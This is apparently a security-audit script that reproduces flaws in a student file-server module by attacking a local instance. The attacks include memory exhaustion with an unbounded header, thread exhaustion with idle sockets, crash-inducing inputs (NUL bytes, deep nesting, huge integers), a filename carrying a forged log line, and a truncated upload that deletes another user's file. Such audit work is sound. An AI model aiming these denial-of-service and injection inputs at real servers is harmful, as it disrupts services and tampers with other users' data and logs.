"""Audit repros for ai/file_service/file_server.py (run with venv_files)."""
import ctypes
import ctypes.wintypes
import io
import json
import logging
import os
import socket
import sys
import tempfile
import threading
import time

sys.path.insert(0, r"c:\Users\erizo\Desktop\zos\project\cisc545_repo\ai\file_service")
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import file_server  # noqa: E402
import stub_api  # noqa: E402


class PROCESS_MEMORY_COUNTERS(ctypes.Structure):
    _fields_ = [("cb", ctypes.wintypes.DWORD), ("PageFaultCount", ctypes.wintypes.DWORD),
                ("PeakWorkingSetSize", ctypes.c_size_t), ("WorkingSetSize", ctypes.c_size_t),
                ("QuotaPeakPagedPoolUsage", ctypes.c_size_t), ("QuotaPagedPoolUsage", ctypes.c_size_t),
                ("QuotaPeakNonPagedPoolUsage", ctypes.c_size_t), ("QuotaNonPagedPoolUsage", ctypes.c_size_t),
                ("PagefileUsage", ctypes.c_size_t), ("PeakPagefileUsage", ctypes.c_size_t)]


def rss_mb():
    k = ctypes.windll.kernel32
    k.GetCurrentProcess.restype = ctypes.wintypes.HANDLE
    k.K32GetProcessMemoryInfo.argtypes = [ctypes.wintypes.HANDLE, ctypes.c_void_p, ctypes.wintypes.DWORD]
    c = PROCESS_MEMORY_COUNTERS()
    c.cb = ctypes.sizeof(c)
    k.K32GetProcessMemoryInfo(k.GetCurrentProcess(), ctypes.byref(c), c.cb)
    return c.PagefileUsage / 2**20


class MemStore:
    def __init__(self):
        self.rows = []

    def add_file(self, owner, filename, size, stored_path):
        self.rows.append({"filename": filename, "size": size, "owner": owner})
        return len(self.rows)

    def list_files(self):
        return list(self.rows)


log_buf = io.StringIO()
logging.basicConfig(level=logging.INFO, stream=log_buf, format="%(asctime)s %(levelname)s %(message)s")
stderr_buf = io.StringIO()

api = stub_api.start()
storage = tempfile.mkdtemp(prefix="fs_audit_")
store = MemStore()
srv = file_server.FileServer(("127.0.0.1", 0), storage, store, api, 5.0)
# socketserver.handle_error prints the traceback to stderr; capture it.
srv.handle_error = lambda req, addr: stderr_buf.write(__import__("traceback").format_exc())
threading.Thread(target=srv.serve_forever, daemon=True).start()
PORT = srv.server_address[1]


def conn():
    s = socket.create_connection(("127.0.0.1", PORT), timeout=5)
    return s, s.makefile("rb")


def req(header, body=b""):
    s, f = conn()
    s.sendall(json.dumps(header).encode() + b"\n" + body)
    try:
        line = f.readline()
    except OSError as e:
        line = repr(e).encode()
    s.close()
    return line


print("=== A: pre-auth unbounded header line (memory) ===")
before = rss_mb()
s, _ = conn()
chunk = b"A" * (1 << 20)
for _ in range(300):          # 300 MiB, no newline, no token
    s.sendall(chunk)
time.sleep(1.5)
after = rss_mb()
print("server process commit (private bytes): before %.0f MiB, after 300 MiB w/o newline %.0f MiB" % (before, after))
s.close()
time.sleep(1)

print("=== B: pre-auth idle connections pin one thread each ===")
t0 = threading.active_count()
idle = [socket.create_connection(("127.0.0.1", PORT)) for _ in range(200)]
time.sleep(1)
print("threads before %d, with 200 idle unauthenticated sockets %d" % (t0, threading.active_count()))
time.sleep(12)
print("after 12 s idle: threads %d (no timeout closes them)" % threading.active_count())
for x in idle:
    x.close()
time.sleep(1)

print("=== C: unhandled exceptions (no reply, traceback) ===")
stderr_buf.truncate(0); stderr_buf.seek(0)
print("non-latin-1 token :", req({"type": "LIST", "token": "\u4e00"}))
print("huge int in header:", end=" ")
s, f = conn(); s.sendall(b'{"type":"LIST","token":"alice_1","x":' + b"9" * 5000 + b"}\n")
print(f.readline()); s.close()
print("NUL in filename DL:", req({"type": "DOWNLOAD", "token": "alice_1", "filename": "a\x00b"}))
print("deep nesting      :", end=" ")
s, f = conn(); s.sendall(b"[" * 200000 + b"\n"); print(f.readline()); s.close()
time.sleep(0.5)
tb = stderr_buf.getvalue()
for name in ("UnicodeEncodeError", "ValueError: Exceeds the limit", "embedded null", "RecursionError"):
    print("  traceback contains %-32s %s" % (name, name in tb))
print("server still up:", req({"type": "LIST", "token": "alice_1"})[:40])

print("=== D: log injection via filename ===")
log_buf.truncate(0); log_buf.seek(0)
fake = "x.txt by alice (1 bytes) -> /x\n2026-11-29 10:00:00,000 INFO DOWNLOAD payroll.xlsx by carol (99 bytes)"
print(req({"type": "UPLOAD", "token": "bob_1", "filename": fake.replace("/", "_"), "size": 1}, b"z"))
print("log tail:\n" + "\n".join(log_buf.getvalue().splitlines()[-3:]))

print("=== E: truncated UPLOAD deletes victim's file, DB row stays ===")
print(req({"type": "UPLOAD", "token": "alice_1", "filename": "secret.txt", "size": 6}, b"secret"))
s, f = conn()
s.sendall(json.dumps({"type": "UPLOAD", "token": "bob_1", "filename": "secret.txt", "size": 10}).encode() + b"\n")
time.sleep(0.5); s.shutdown(socket.SHUT_WR); f.readline(); s.close(); time.sleep(1.0)
print("on disk:", os.path.exists(os.path.join(storage, "secret.txt")))
print("LIST:", req({"type": "LIST", "token": "alice_1"}))
print("alice DOWNLOAD:", req({"type": "DOWNLOAD", "token": "alice_1", "filename": "secret.txt"}))
srv.shutdown()
